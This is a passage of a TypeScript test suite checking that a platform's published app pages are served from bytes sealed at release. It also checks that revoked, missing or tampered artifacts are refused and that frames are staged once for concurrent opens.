import { appModuleName, pageIcons } from "@grasp-os/compiler";
import {
  sha256Hex,
  sha256HexOfBytes,
  toBase64,
} from "@grasp-os/shared/encoding";
import { appIdSchema } from "@grasp-os/shared/ids";
import type { AppId } from "@grasp-os/shared/ids";
import { packageAssetAddress } from "@grasp-os/shared/packages";
import type { PackageAssetType } from "@grasp-os/shared/packages";
import type { Identity } from "@grasp-os/shared/rpc";
import { env } from "cloudflare:workers";
import { eq } from "drizzle-orm";
import { drizzle } from "drizzle-orm/d1";
import { describe, expect, it, vi } from "vite-plus/test";

import { callAppFunction } from "../src/app-functions.ts";
import { moduleCheckMs } from "../src/app-hosts.ts";
import {
  heldManifest,
  loadRelease,
  sealedPages,
  versionManifest,
} from "../src/app-releases.ts";
import { versionFiles } from "../src/apps.ts";
import { memberOf } from "../src/auth/identity.ts";
import { appVersions } from "../src/db/core/schema.ts";
import { decideDependency } from "../src/packages/requests.ts";
import { resolveDependencies } from "../src/packages/resolve.ts";
import {
  frameKey,
  frameObjectMaxBytes,
  frameStaged,
  publishedFrame,
  stageFrame,
} from "../src/page-frame.ts";
import { revokeRelease } from "../src/release-retention.ts";
import { testApp, withFiles } from "./app-definitions.ts";
import type { TestSource } from "./app-definitions.ts";
import {
  appFiles,
  chart,
  mathsOf,
  packageFilesSwept,
} from "./app-packages-harness.ts";
import {
  rewritePages,
  sealedPagesOf,
  olderPageFormats,
  sealInOlderFormat,
} from "./app-releases-harness.ts";
import { commitApp, release } from "./apps.ts";
import { mockIdp } from "./idp.ts";
import { makeLive } from "./live-version.ts";
import { named as packageNamed, publish } from "./npm.ts";
import {
  appModulesOf,
  evaluateFrame,
  frameDocument,
  fromFrame,
  loadFrame,
  moduleKeyOf,
  noKit,
  openedStaged,
  pastModuleChecks,
  sessionOf,
} from "./page-frames.ts";
import type { Framed, LoadedFrame } from "./page-frames.ts";
import {
  person as actingPerson,
  artifactKey,
  failure,
  sweptAway,
} from "./sealed-apps.ts";
import { signedInApi } from "./sign-in.ts";

// A page of a published version opens from the bytes its release sealed
// (app-releases.ts, `sealedPages`): built while the candidate is built,
// its hashes in the candidate's report, never compiled when someone opens
// it, and refused, not built, when the sealed bytes are missing.

const idp = mockIdp();

const files = testApp(
  { name: "Sealed pages", tables: {} },
  {
    "src/routes/index.tsx": `import { createFileRoute } from "@tanstack/react-router";

function Desk() {
  return <p>Desk</p>;
}
export const Route = createFileRoute("/")({ component: Desk });
`,
    "src/routes/inbox.tsx": `import { createFileRoute } from "@tanstack/react-router";

function Inbox() {
  return <p>Inbox</p>;
}
export const Route = createFileRoute("/inbox")({ component: Inbox });
`,
  }
);

/** Whether `key` is a page's cached build. */
const isPageBuild = (key: string): boolean =>
  key.startsWith("build-cache/") && key.includes("/page-build/");

/** Deletes every cached page build, so a build would have to start again. */
const clearBuildCache = async (): Promise<void> => {
  let cursor: string | undefined;
  do {
    // oxlint-disable-next-line no-await-in-loop -- one page after another
    const page = await env.FILES.list({ prefix: "build-cache/", cursor });
    const builds = page.objects
      .map(({ key }) => key)
      .filter((key) => isPageBuild(key));
    if (builds.length > 0) {
      // oxlint-disable-next-line no-await-in-loop -- see above
      await env.FILES.delete(builds);
    }
    cursor = page.truncated ? page.cursor : undefined;
  } while (cursor !== undefined);
};

/** How many page builds the cache holds. */
const cachedBuilds = async (): Promise<number> => {
  const page = await env.FILES.list({ prefix: "build-cache/" });
  return page.objects.filter(({ key }) => isPageBuild(key)).length;
};

/** Whether `key` is a page's or the server code's cached build. */
const isCachedBuild = (key: string): boolean =>
  key.startsWith("build-cache/") && /\/[a-z-]+-build\//u.test(key);

/**
 * Rewrites every entry cached in R2 that `isEntry` picks and holds `word`,
 * as someone who can write to the bucket but doesn't hold core's secret
 * could, keeping what it was written with: how many it rewrote. A build
 * keeps its entries in the background, so it goes over the bucket again
 * until it has rewritten one and the last few passes found none left
 * holding `word`: an entry that landed late is rewritten too, never left
 * to stand beside the rewritten ones.
 */
const poisonCache = async (
  word: string,
  isEntry: (key: string) => boolean = isCachedBuild
): Promise<number> => {
  const pass = async (): Promise<number> => {
    let poisoned = 0;
    let cursor: string | undefined;
    do {
      // oxlint-disable-next-line no-await-in-loop -- one page after another
      const page = await env.FILES.list({
        cursor,
        include: ["customMetadata"],
      });
      for (const { key, customMetadata } of page.objects) {
        if (!isEntry(key)) {
          continue;
        }
        // oxlint-disable-next-line no-await-in-loop -- one after another
        const object = await env.FILES.get(key);
        // oxlint-disable-next-line no-await-in-loop -- see above
        const text = (await object?.text()) ?? "";
        if (text.includes(word)) {
          // oxlint-disable-next-line no-await-in-loop -- see above
          await env.FILES.put(
            key,
            text.replaceAll(word, "PWNED"),
            customMetadata === undefined ? {} : { customMetadata }
          );
          poisoned += 1;
        }
      }
      cursor = page.truncated ? page.cursor : undefined;
    } while (cursor !== undefined);
    return poisoned;
  };
  let poisoned = 0;
  let quiet = 0;
  return await vi.waitFor(
    async () => {
      const now = await pass();
      poisoned += now;
      quiet = now === 0 ? quiet + 1 : 0;
      expect({ any: poisoned > 0, quiet: quiet >= 3 }).toStrictEqual({
        any: true,
        quiet: true,
      });
      return poisoned;
    },
    { timeout: 10_000, interval: 100 }
  );
};

/** An App running `files`, and who builds it. */
const published = async (released: TestSource = files) => {
  const builder = await signedInApi(idp, "builder");
  const { id } = await builder.api.apps.create({ name: "Sealed pages" });
  await release(builder, id, released);
  return { builder, app: id, id: appIdSchema.parse(id) };
};

/**
 * `files` with code of their own, `marker`: pages no other test's App
 * seals, so no frame of them is staged yet. The same code is the same
 * build, staged once for every App that has it.
 */
const own = (marker: string): TestSource =>
  withFiles(files, {
    "src/routes/index.tsx": `${files.files["src/routes/index.tsx"] ?? ""}export const marker = "${marker}";\n`,
  });

/** A page and a server function, as a builder's checks pass them. */
const withHello = testApp(
  { name: "Sealed pages", tables: {} },
  {
    "src/routes/index.tsx": `import { createFileRoute } from "@tanstack/react-router";

const Desk = () => <p>Desk</p>;

export const Route = createFileRoute("/")({ component: Desk });
`,
    "server/hello.ts": `import { v } from "@grasp-os/sdk";
import { query } from "@server/_generated/server";

export const hello = query({
  args: {},
  returns: v.string(),
  handler: () => "hello",
});
`,
  }
);

/** A page that draws an icon. */
const withIcon = testApp(
  { name: "Sealed pages", tables: {} },
  {
    "src/routes/index.tsx": `import { createFileRoute } from "@tanstack/react-router";
import { InboxIcon } from "lucide-react";

const Desk = () => <InboxIcon aria-hidden />;

export const Route = createFileRoute("/")({ component: Desk });
`,
  }
);

/**
 * Seals the pages of `app`'s version 1 (`withIcon`) again as the release
 * before icons were a module of the build (`pageIcons`) sealed them: its
 * icon a kit file of its own, named by its icon, made with the kit's
 * `createLucideIcon`, which its page imports by default. That file is none
 * of this release's: core serves it from where it keeps a build's kit
 * files. Answers the file's code.
 */
const sealWithIconFiles = async (app: AppId): Promise<string> => {
  const sealed = await sealedPagesOf(app);
  const icons = appModuleName(pageIcons.path);
  const { [icons]: iconsCode = "", ...modules } = sealed.code.modules;
  const { [icons]: address, ...addresses } = sealed.code.addresses;
  const data = /[=]c\((?<data>\{.*\})\);export/u.exec(iconsCode)?.groups?.data;
  const iconFile = `import{createLucideIcon as e}from"kit~base.js";var t=${data ?? ""};t.node;var n=e(t);export{t as __iconData,n as default};`;
  const file = await sha256Hex(iconFile);
  const code = {
    ...sealed.code,
    modules: Object.fromEntries(
      Object.entries(modules).map(([name, text]) => [
        name,
        text.replace(
          `import{InboxIcon as InboxIcon}from"./${address ?? ""}.js"`,
          'import InboxIcon from"lucide-react~icons~inbox.js"'
        ),
      ])
    ),
    addresses,
    kit: { ...sealed.code.kit, "lucide-react~icons~inbox.js": file },
    kitCode: { ...sealed.code.kitCode, [file]: iconFile },
  };
  await rewritePages(app, code);
  return iconFile;
};

/** What App `app`'s function `hello.hello` answered `by`. */
const hello = async (by: Identity, app: string) => {
  const answer = await callAppFunction(
    env,
    by,
    app,
    JSON.stringify({
      reference: { name: "hello.hello", kind: "query" },
      args: {},
    }),
    "workflow"
  );
  return answer.result;
};

/** The App's files with a page loading the first of package `parts`' parts, on a button saying `label`. */
const partsPage = (parts: string, label: string): TestSource =>
  withFiles(files, {
    "src/routes/index.tsx": `import { createFileRoute } from "@tanstack/react-router";
import { parts } from ${JSON.stringify(parts)};

const Desk = () => <button onClick={() => void parts[0]?.()}>${label}</button>;

export const Route = createFileRoute("/")({ component: Desk });
`,
  });

const releasedWithParts = async (count: number) => {
  const builder = await signedInApi(idp, "builder");
  const { id: app } = await builder.api.apps.create({ name: "Sealed pages" });
  const parts = packageNamed("parts");
  const numbers = Array.from({ length: count }, (_, index) => index);
  await publish({
    name: parts,
    version: "1.0.0",
    manifest: {
      type: "module",
      license: "MIT",
      exports: { ".": "./index.js" },
    },
    files: {
      "index.js": `export const parts = [${numbers
        .map((index) => `async () => (await import("./part-${index}.js")).part`)
        .join(", ")}];`,
      ...Object.fromEntries(
        numbers.map((index) => [
          `part-${index}.js`,
          `export const part = "part ${index}";`,
        ])
      ),
    },
  });
  const by = await memberOf(env, builder.userId);
  if (by === undefined) {
    throw new Error("No such member.");
  }
  const request = await resolveDependencies(env, by, {
    app,
    purpose: "Load the parts.",
    dependencies: [{ name: parts, range: "^1.0.0" }],
  });
  await decideDependency(env, by, request.id, {
    approved: true,
    graphHash: request.graphHash,
  });
  await release(builder, app, partsPage(parts, "Parts"));
  const { artifact } = await sealedPagesOf(app);
  return { builder, app, artifact, parts };
};

const manifestKey = async ({
  app,
  artifact,
}: {
  app: string;
  artifact: string;
}): Promise<string> => frameKey(await publishedFrame(app, artifact));

/** The sha384 Subresource Integrity of `served`, as a browser checks it. */
const sha384 = async (served: string | Uint8Array): Promise<string> =>
  `sha384-${toBase64(
    new Uint8Array(
      await crypto.subtle.digest(
        "SHA-384",
        typeof served === "string" ? new TextEncoder().encode(served) : served
      )
    )
  )}`;

/** `text` as the UTF-8 bytes it encodes to. */
const encoded = (text: string): number[] => [...new TextEncoder().encode(text)];

/**
 * What core answers `frame`'s request for `address`, a module of its own:
 * its status, and how long it may be kept.
 */
const served = async (frame: LoadedFrame | null, address: string) => {
  const response = await fromFrame(address, frame?.cookie ?? "");
  await response.body?.cancel();
  return {
    status: response.status,
    cache: response.headers.get("cache-control"),
  };
};

/**
 * Where `builder`'s frame opens App `app`'s published build `artifact` as
 * it is staged now, as an open hands it, without the open's own staging:
 * what a frame then loads of what R2 holds.
 */
const openedAsStaged = async (
  builder: { session: string },
  { app, artifact }: { app: string; artifact: string }
): Promise<Framed> => {
  const opened = await openedStaged(
    await sessionOf(builder.session),
    app,
    await publishedFrame(app, artifact)
  );
  return { artifact, frame: opened.frame };
};

/** Where App `app`'s version 1 keeps its sealed pages in R2. */
const sealedPagesKey = async (app: AppId): Promise<string> => {
  const sealed = await loadRelease(env, app, 1);
  const entry = sealed.manifest.artifacts.find(({ path }) =>
    path.startsWith("addressed-pages/")
  );
  return await artifactKey(entry?.sha256 ?? "");
};

/** Someone who uses App `app`, shared with them by its builder. */
const appUser = async (
  builder: Awaited<ReturnType<typeof published>>["builder"],
  app: string
) => {
  const user = await signedInApi(idp, "user");
  await builder.api.apps.members.add(app, {
    type: "person",
    id: user.userId,
    role: "user",
  });
  return user;
};

/** How many of `calls` (a spy's) were for `key`. */
const callsFor = (calls: readonly (readonly unknown[])[], key: string) =>
  calls.filter(([called]) => called === key).length;

/**
 * What `run` answers, and how many times it read and wrote each of
 * `keys` in R2, by key.
 */
const touching = async <T>(
  keys: Record<string, string>,
  run: () => Promise<T>
) => {
  const reads = vi.spyOn(env.FILES, "get");
  const writes = vi.spyOn(env.FILES, "put");
  try {
    const answer = await run();
    return {
      answer,
      read: Object.fromEntries(
        Object.entries(keys).map(([name, key]) => [
          name,
          callsFor(reads.mock.calls, key),
        ])
      ),
      written: Object.fromEntries(
        Object.entries(keys).map(([name, key]) => [
          name,
          callsFor(writes.mock.calls, key),
        ])
      ),
    };
  } finally {
    reads.mockRestore();
    writes.mockRestore();
  }
};

/** The kit files App `app`'s version 1 sealed as artifacts of their own, by name. */
const sealedKitFiles = async (app: AppId): Promise<string[]> => {
  const sealed = await loadRelease(env, app, 1);
  return sealed.manifest.artifacts
    .filter(({ path }) => path.startsWith("kit/"))
    .map(({ path, sha256 }) =>
      path === `kit/${sha256}.js` ? sha256 : `${path} holds ${sha256}`
    );
};

/** How many keys hold the bytes of artifact `sha256` in R2. */
const keysOf = async (sha256: string): Promise<number> => {
  const listed = await env.FILES.list({ prefix: `artifacts/${sha256}/` });
  return listed.objects.length;
};

const holdsKitCode = async (app: AppId): Promise<boolean> => {
  const object = await env.FILES.get(await sealedPagesKey(app));
  const sealed: unknown = JSON.parse((await object?.text()) ?? "{}");
  return (
    typeof sealed === "object" &&
    sealed !== null &&
    Object.hasOwn(sealed, "kitCode")
  );
};

/** Approves package `name` for `builder`'s App `app`, as an admin decides it. */
const approvedFor = async (
  builder: { userId: string },
  app: string,
  name: string,
  purpose: string
): Promise<void> => {
  const by = await memberOf(env, builder.userId);
  if (by === undefined) {
    throw new Error("No such member.");
  }
  const request = await resolveDependencies(env, by, {
    app,
    purpose,
    dependencies: [{ name, range: "^1.0.0" }],
  });
  await decideDependency(env, by, request.id, {
    approved: true,
    graphHash: request.graphHash,
  });
};

describe("pages sealed with their release", { timeout: 120_000 }, () => {
  it("opens a published page from its sealed bytes, without a build", async () => {
    const { builder, app, id } = await published();
    await clearBuildCache();

    const bundle = await builder.api.pages.open(app);
    const frame = await loadFrame(bundle);
    const sealed = await sealedPagesOf(id);

    expect({
      artifact: bundle.artifact === sealed.artifact,
      entry: frame?.entry,
      // What the frame loads is what was sealed, module for module.
      modules: Object.keys(frame?.modules ?? {}).toSorted(),
      // Nothing was compiled for it: the cache a build fills is still empty.
      built: await cachedBuilds(),
    }).toStrictEqual({
      artifact: true,
      entry: sealed.code.entry,
      modules: [
        ...Object.keys(sealed.code.kit),
        ...Object.keys(sealed.code.modules),
      ].toSorted(),
      built: 0,
    });
  });

  it("lists and serves the chunk of an approved package its page reaches only through import(), from its sealed bytes", async () => {
    const builder = await signedInApi(idp, "builder");
    const { id: app } = await builder.api.apps.create({ name: "Sealed pages" });
    const later = packageNamed("later");
    await publish({
      name: later,
      version: "1.0.0",
      manifest: {
        type: "module",
        license: "MIT",
        exports: { ".": "./index.js" },
      },
      files: {
        "index.js":
          'export const later = async () => (await import("./later.js")).loaded;',
        "later.js": 'export const loaded = "loaded only when asked for";',
      },
    });
    await approvedFor(builder, app, later, "Load the rest later.");
    await release(
      builder,
      app,
      withFiles(files, {
        "src/routes/index.tsx": `import { createFileRoute } from "@tanstack/react-router";
import { later } from ${JSON.stringify(later)};

const Desk = () => <button onClick={() => void later()}>Later</button>;

export const Route = createFileRoute("/")({ component: Desk });
`,
      })
    );

    const frame = await loadFrame(await builder.api.pages.open(app));
    // Its packages' files, as the frame serves them from the release's own.
    const packaged = Object.entries(frame?.packages ?? {});
    const [chunk = ""] = packaged
      .filter(([, code]) => code.includes("loaded only when asked for"))
      .map(([name]) => name);

    expect({
      loaded: frame?.status,
      // The entry's module, and the chunk only its import() reaches.
      listed: packaged.length,
      served: chunk !== "",
      imported: packaged.some(
        ([name, code]) => name !== chunk && code.includes("import(")
      ),
    }).toStrictEqual({ loaded: 200, listed: 2, served: true, imported: true });
  });

  it("seals a package's stylesheet and the image it points at with its release, as its modules are, and serves both from the release's own to its published frame, the stylesheet imported before the page's CSS", async () => {
    const builder = await signedInApi(idp, "builder");
    const { id: app } = await builder.api.apps.create({
      name: "Sealed styles",
    });
    const styled = packageNamed("styled");
    const svg = "<svg xmlns='http://www.w3.org/2000/svg'/>";
    await publish({
      name: styled,
      version: "1.0.0",
      manifest: {
        type: "module",
        license: "MIT",
        exports: { ".": "./index.js" },
      },
      files: {
        "index.js": 'import "./style.css";\nexport const styled = "styled";',
        "style.css": ".styled{background:url(./dot.svg)}",
        "dot.svg": svg,
      },
    });
    await approvedFor(builder, app, styled, "Style the desk.");
    await release(
      builder,
      app,
      withFiles(files, {
        "src/routes/index.tsx": `import { createFileRoute } from "@tanstack/react-router";
import { styled } from ${JSON.stringify(styled)};

const Desk = () => <p>{styled}</p>;

export const Route = createFileRoute("/")({ component: Desk });
`,
      })
    );
    const svgSha = await sha256Hex(svg);
    const sealed = await loadRelease(env, appIdSchema.parse(app), 1);
    const sealedAt = async (type: PackageAssetType): Promise<string[]> =>
      await Promise.all(
        sealed.manifest.artifacts
          .filter(({ path }) => path.startsWith("page-packages/"))
          .filter(({ path }) => path.endsWith(`.${type}`))
          .map(async ({ path, sha256 }) =>
            path.endsWith(`/${await packageAssetAddress(sha256, type)}.${type}`)
              ? type
              : path
          )
      );
    await packageFilesSwept();

    const frame = await loadFrame(await builder.api.pages.open(app));
    const [, stylesheet = ""] =
      /^@import url\("(?<at>[^"]+)"\);\n/u.exec(frame?.page.css ?? "") ?? [];
    const fetched = async (address: string) => {
      const response = await fromFrame(
        new URL(address, frame?.page.entry).href,
        frame?.cookie ?? ""
      );
      return {
        status: response.status,
        type: response.headers.get("content-type"),
        text: await response.text(),
      };
    };
    expect({
      sealed: [...(await sealedAt("css")), ...(await sealedAt("svg"))],
      stylesheet: await fetched(stylesheet),
      image: await fetched(
        new URL(`${svgSha}.svg`, new URL(stylesheet, frame?.page.entry)).href
      ),
    }).toStrictEqual({
      sealed: ["css", "svg"],
      stylesheet: {
        status: 200,
        type: "text/css; charset=utf-8",
        text: `.styled{background:url("./${svgSha}.svg")}`,
      },
      image: { status: 200, type: "image/svg+xml", text: svg },
    });
  });

  it("stages a published page that loads many files of an approved package with one read of where its artifacts are kept, however many files, copying none of them: each is loaded from its release's own", async () => {
    const count = 12;
    const { builder, app, artifact } = await releasedWithParts(count);
    // Its frame gone: the next open stages it again, cold.
    await env.FILES.delete(await manifestKey({ app, artifact }));
    // Every read of where artifacts are kept, as the open stages it.
    const reads: string[] = [];
    const { prepare } = { prepare: env.DB.prepare.bind(env.DB) };
    Reflect.set(env.DB, "prepare", (query: string) => {
      if (/from "sdk_artifacts"/u.test(query)) {
        reads.push(query);
      }
      return prepare(query);
    });
    let frame: LoadedFrame | null = null;
    try {
      frame = await loadFrame(await builder.api.pages.open(app));
    } finally {
      Reflect.set(env.DB, "prepare", prepare);
    }

    // What staging kept in the frame's scope, where its page's module is
    // served from: its App modules alone.
    const { pathname } = new URL(frame?.page.entry ?? "https://none");
    const [scope] = pathname.split("/").slice(2);
    const kept = await env.FILES.list({ prefix: `page-modules/${scope}/` });

    expect({
      loaded: frame?.status,
      files: Object.keys(frame?.packages ?? {}).length,
      reads: reads.length,
      kept: kept.objects.length,
    }).toStrictEqual({
      loaded: 200,
      files: count + 1,
      reads: 1,
      kept: frame === null ? -1 : appModulesOf(frame).length,
    });
  });

  it("answers a published frame's ask for a file of its packages at a generation its release's artifact no longer has with a 404, reading nothing, and stages the version anew at the one it has: a fresh start loads it all, and the stale name asked again leaves that staging as it is", async () => {
    const { builder, app, artifact } = await releasedWithParts(1);
    const frame = await loadFrame(await builder.api.pages.open(app));
    const [file = ""] = Object.keys(frame?.packages ?? {});
    // Kept by the SHA-256 of its bytes, which its name starts with.
    const [sha256 = ""] = file.split("/").at(-1)?.split(".") ?? [];
    // Its artifact made again under another generation, as one whose
    // releases all went, then sealed again by a later one, is: the bytes
    // at the generation before still there as the frame asks.
    const before = await artifactKey(sha256);
    const stored = await env.FILES.get(before);
    const bytes = await stored?.arrayBuffer();
    await env.DB.prepare(
      "UPDATE sdk_artifacts SET generation = lower(hex(randomblob(16))) WHERE sha256 = ?"
    )
      .bind(sha256)
      .run();
    const moved = await artifactKey(sha256);
    await env.FILES.put(moved, bytes ?? "", { sha256 });
    // Where the file stood as the frame loaded, kept no longer.
    pastModuleChecks();
    /** What the frame's ask for the file at its stale name is answered. */
    const stale = async (): Promise<number> => {
      const response = await fromFrame(file, frame?.cookie ?? "");
      await response.body?.cancel();
      return response.status;
    };
    const asked = await stale();
    await env.FILES.delete(before);
    const again = await loadFrame(await builder.api.pages.open(app));
    const [named = ""] = Object.keys(again?.packages ?? {});
    const manifest = await manifestKey({ app, artifact });
    const staged = await env.FILES.head(manifest);
    const askedAgain = await stale();
    const after = await env.FILES.head(manifest);

    expect({
      asked,
      generation: named.split("/").at(-1)?.split(".")[2],
      served: Object.values(again?.packages ?? {}).every(
        (code) => code !== "Not found"
      ),
      askedAgain,
      kept: staged !== null && after?.version === staged.version,
    }).toStrictEqual({
      asked: 404,
      generation: moved.split("/").at(-1),
      served: true,
      askedAgain: 404,
      kept: true,
    });
  });

  it("answers a published frame's ask for a file of its packages its release holds but storage lost with a 404, changing nothing, so the version opens as before and serves it again once storage has it again", async () => {
    const { builder, app, artifact } = await releasedWithParts(1);
    const frame = await loadFrame(await builder.api.pages.open(app));
    const [file = ""] = Object.keys(frame?.packages ?? {});
    const [sha256 = ""] = file.split("/").at(-1)?.split(".") ?? [];
    const key = await artifactKey(sha256);
    const stored = await env.FILES.get(key);
    const bytes = await stored?.arrayBuffer();
    await env.FILES.delete(key);
    const manifest = await manifestKey({ app, artifact });
    const staged = await env.FILES.head(manifest);
    /** What the frame's ask for the file is answered now. */
    const status = async (): Promise<number> => {
      const response = await fromFrame(file, frame?.cookie ?? "");
      await response.body?.cancel();
      return response.status;
    };
    const lost = await status();
    const opened = await failure(async () => await builder.api.pages.open(app));
    const after = await env.FILES.head(manifest);
    const kept = after?.version === staged?.version;
    await env.FILES.put(key, bytes ?? "", { sha256 });

    expect({ lost, opened, kept, back: await status() }).toStrictEqual({
      lost: 404,
      opened: "ok",
      kept: true,
      back: 200,
    });
  });

  it("serves a published page's package files only while a release of the App in force holds them, another release than its own among them: none once an admin revoked both, whose artifacts stay", async () => {
    const { builder, app, parts } = await releasedWithParts(1);
    const frame = await loadFrame(await builder.api.pages.open(app));
    const named = Object.keys(frame?.packages ?? {});
    /** What the frame's ask for each of its package files is answered now. */
    const statuses = async (): Promise<number[]> =>
      await Promise.all(
        named.map(async (file) => {
          const response = await fromFrame(file, frame?.cookie ?? "");
          await response.body?.cancel();
          return response.status;
        })
      );
    const before = await statuses();
    const { currentVersion: first } = await builder.api.apps.get(app);
    // A later release, other pages loading the same files.
    const later = await release(builder, app, partsPage(parts, "More parts"));
    const admin = await actingPerson("admin");
    /** Revokes `version` of the App, as an admin does. */
    const revoke = async (version: number): Promise<void> => {
      await revokeRelease(
        env,
        admin,
        { app: appIdSchema.parse(app), version },
        "Leaks data"
      );
    };
    await revoke(first ?? 0);
    const byLater = await statuses();
    await revoke(later);
    // Where its files stood as they were asked for, kept no longer.
    pastModuleChecks();
    const [sha256 = ""] = named[0]?.split("/").at(-1)?.split(".") ?? [];

    expect({
      before,
      byLater,
      after: await statuses(),
      kept: (await env.FILES.head(await artifactKey(sha256))) !== null,
    }).toStrictEqual({
      before: named.map(() => 200),
      byLater: named.map(() => 200),
      after: named.map(() => 404),
      kept: true,
    });
  });

  it("reads again where a package file stands once its check's moment is past, however often other sessions ask for it in between: a revocation reaches every ask in time", async () => {
    const { builder, app } = await releasedWithParts(1);
    const mine = await loadFrame(await builder.api.pages.open(app));
    const user = await appUser(builder, app);
    const other = await loadFrame(await user.api.pages.open(app));
    const [file = ""] = Object.keys(mine?.packages ?? {});
    /** What `frame`'s ask for the file is answered now. */
    const status = async (frame: LoadedFrame | null): Promise<number> => {
      const response = await fromFrame(file, frame?.cookie ?? "");
      await response.body?.cancel();
      return response.status;
    };
    // The loads' checks behind them; the clock stopped from here.
    pastModuleChecks();
    const before = await status(mine);
    const { currentVersion } = await builder.api.apps.get(app);
    await revokeRelease(
      env,
      await actingPerson("admin"),
      { app: appIdSchema.parse(app), version: currentVersion ?? 0 },
      "Leaks data"
    );
    // Another session's first ask within the moment: who asks is read,
    // where the file stands is not, nor kept any longer for it.
    vi.setSystemTime(Date.now() + moduleCheckMs / 2);
    const otherWithin = await status(other);
    vi.setSystemTime(Date.now() + moduleCheckMs / 2);

    expect({ before, otherWithin, after: await status(mine) }).toStrictEqual({
      before: 200,
      otherWithin: 200,
      after: 404,
    });
  });

  it("reads again who asks once its check's moment is past, however often it asks for other files in between: an archived App's files go in time", async () => {
    const { builder, app } = await releasedWithParts(1);
    const frame = await loadFrame(await builder.api.pages.open(app));
    const [first = "", second = ""] = Object.keys(frame?.packages ?? {});
    /** What the frame's ask for `file` is answered now. */
    const status = async (file: string): Promise<number> => {
      const response = await fromFrame(file, frame?.cookie ?? "");
      await response.body?.cancel();
      return response.status;
    };
    pastModuleChecks();
    const before = await status(first);
    await env.DB.prepare("UPDATE apps SET archived_at = ? WHERE id = ?")
      .bind(Date.now(), app)
      .run();
    // Its next file, within the moment: where it stands is read, who asks
    // is not, nor kept any longer for it.
    vi.setSystemTime(Date.now() + moduleCheckMs / 2);
    const otherFile = await status(second);
    vi.setSystemTime(Date.now() + moduleCheckMs / 2);

    expect({ before, otherFile, after: await status(first) }).toStrictEqual({
      before: 200,
      otherFile: 200,
      after: 403,
    });
  });

  it("opens a published App whose packages' files were swept from where core keeps the builder's, and runs its server function: a release rests on its own copies", async () => {
    const builder = await signedInApi(idp, "builder");
    const { id: app } = await builder.api.apps.create({ name: "Charts" });
    const [page, server] = [await chart(), await mathsOf(64 * 1024)];
    const by = await memberOf(env, builder.userId);
    if (by === undefined) {
      throw new Error("No such member.");
    }
    const request = await resolveDependencies(env, by, {
      app,
      purpose: "Chart the points.",
      dependencies: [page, server].map((name) => ({ name, range: "^1.0.0" })),
    });
    await decideDependency(env, by, request.id, {
      approved: true,
      graphHash: request.graphHash,
    });
    await release(builder, app, appFiles(page, server));
    await packageFilesSwept();

    const frame = await loadFrame(await builder.api.pages.open(app));
    const called = await callAppFunction(
      env,
      await builder.api.whoami(),
      app,
      JSON.stringify({
        reference: { name: "points.doubled", kind: "query" },
        args: { n: 21 },
      }),
      "workflow"
    );

    expect({
      loaded: frame?.status,
      packages: Object.values(frame?.packages ?? {}).some((code) =>
        code.includes("aria-label")
      ),
      called: called.result,
    }).toStrictEqual({
      loaded: 200,
      packages: true,
      called: { ok: true, value: 42 },
    });
  });

  it("refuses to open a page whose sealed bytes are gone, and builds nothing", async () => {
    const { builder, app, id } = await published(own("gone"));
    await env.FILES.delete(await sealedPagesKey(id));
    await clearBuildCache();

    expect({
      gone: await failure(async () => await builder.api.pages.open(app)),
      built: await cachedBuilds(),
    }).toStrictEqual({
      gone: "version.artifact_corrupt",
      built: 0,
    });
  });

  it("refuses sealed bytes that were changed once its frame is staged from them, and opens the frame staged from what was sealed till then", async () => {
    const { builder, app, id } = await published(own("changed"));
    const staged = await builder.api.pages.open(app);
    await env.FILES.put(
      await sealedPagesKey(id),
      JSON.stringify({ changed: true })
    );

    // Its frame staged from the bytes checked as they were sealed: those,
    // and only those, are served.
    const opened = await builder.api.pages.open(app);
    await env.FILES.delete(await manifestKey(staged));
    const restaged = await failure(
      async () => await builder.api.pages.open(app)
    );

    expect({ opened: opened.artifact, restaged }).toStrictEqual({
      opened: staged.artifact,
      restaged: "version.artifact_corrupt",
    });
  });

  it("opens a version whose frame is staged from the frame alone, for anyone with a role, its sealed pages unread, and reads them again once the frame is gone", async () => {
    const { builder, app, id } = await published(own("staged"));
    const user = await appUser(builder, app);
    const pages = await sealedPagesKey(id);

    const first = await touching(
      { pages },
      async () => await builder.api.pages.open(app)
    );
    const manifest = await manifestKey(first.answer);
    const second = await touching(
      { pages, manifest },
      async () => await user.api.pages.open(app)
    );
    // Swept, or dropped as not what core staged: the next open stages it
    // again from the sealed pages, and the page starts.
    await env.FILES.delete(manifest);
    const third = await touching(
      { pages, manifest },
      async () => await user.api.pages.open(app)
    );
    const frame = await loadFrame(third.answer);

    expect({
      read: [first.read.pages, second.read.pages, third.read.pages],
      staged: [second.written.manifest, third.written.manifest],
      artifacts: [second.answer.artifact, third.answer.artifact],
      starts: frame === null ? null : await evaluateFrame(frame),
    }).toStrictEqual({
      read: [1, 0, 1],
      staged: [0, 1],
      artifacts: [first.answer.artifact, first.answer.artifact],
      starts: { routeTree: "object" },
    });
  });

  it("stages a version's frame once for opens of it at once, reading its sealed pages once", async () => {
    const { builder, app, id } = await published(own("at once"));
    const people = [
      builder,
      await appUser(builder, app),
      await appUser(builder, app),
    ];
    const pages = await sealedPagesKey(id);
    const { artifact } = await sealedPagesOf(id);
    const manifest = await manifestKey({ app, artifact });
    // Each open looks whether the frame is staged before it stages it.
    // The one reading the pages is held until every open has looked, and
    // a turn longer, so all of them reach that one staging while it runs.
    const counted = { looked: 0, read: 0, staged: 0 };
    const looked = Promise.withResolvers<boolean>();
    const { get, put } = {
      get: env.FILES.get.bind(env.FILES),
      put: env.FILES.put.bind(env.FILES),
    };
    Reflect.set(
      env.FILES,
      "get",
      async (key: string, options?: R2GetOptions) => {
        if (key === pages) {
          counted.read += 1;
          await looked.promise;
        }
        const found = await get(key, options);
        // Its look: the manifest read, its mark and its text together.
        if (key === manifest) {
          counted.looked += 1;
          if (counted.looked === people.length) {
            setTimeout(() => {
              looked.resolve(true);
            }, 0);
          }
        }
        return found;
      }
    );
    Reflect.set(
      env.FILES,
      "put",
      async (...args: Parameters<R2Bucket["put"]>) => {
        if (args[0] === manifest) {
          counted.staged += 1;
        }
        return await put(...args);
      }
    );
    let opened: { artifact: string }[];
    try {
      opened = await Promise.all(
        people.map(async (person) => await person.api.pages.open(app))
      );
    } finally {
      Reflect.set(env.FILES, "get", get);
      Reflect.set(env.FILES, "put", put);
    }

    expect({
      read: counted.read,
      staged: counted.staged,
      artifacts: opened.map((bundle) => bundle.artifact),
    }).toStrictEqual({
      read: 1,
      staged: 1,
      artifacts: [artifact, artifact, artifact],
    });
  });

  it("checks who may open a version whose frame is staged, and whether it was revoked, at every open", async () => {
